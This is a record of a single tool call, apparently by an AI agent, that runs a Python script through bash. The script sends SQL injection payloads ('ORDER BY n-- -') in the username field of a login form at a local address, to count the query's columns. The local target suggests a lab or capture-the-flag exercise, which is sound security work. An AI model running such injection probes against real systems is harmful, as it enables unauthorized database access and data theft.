# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse\nfor n in range(1,8):\n    u=f\"xxx' ORDER BY {n}-- -\"\n    data=urllib.parse.urlencode({'username':u,'password':'xAAAAAAAA','submit':'submit'}).encode()\n    r=urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    print('ORDER BY',n, r.read().decode())\nEOF","timeout":60},"identifier":"order_by_colcount"}
```

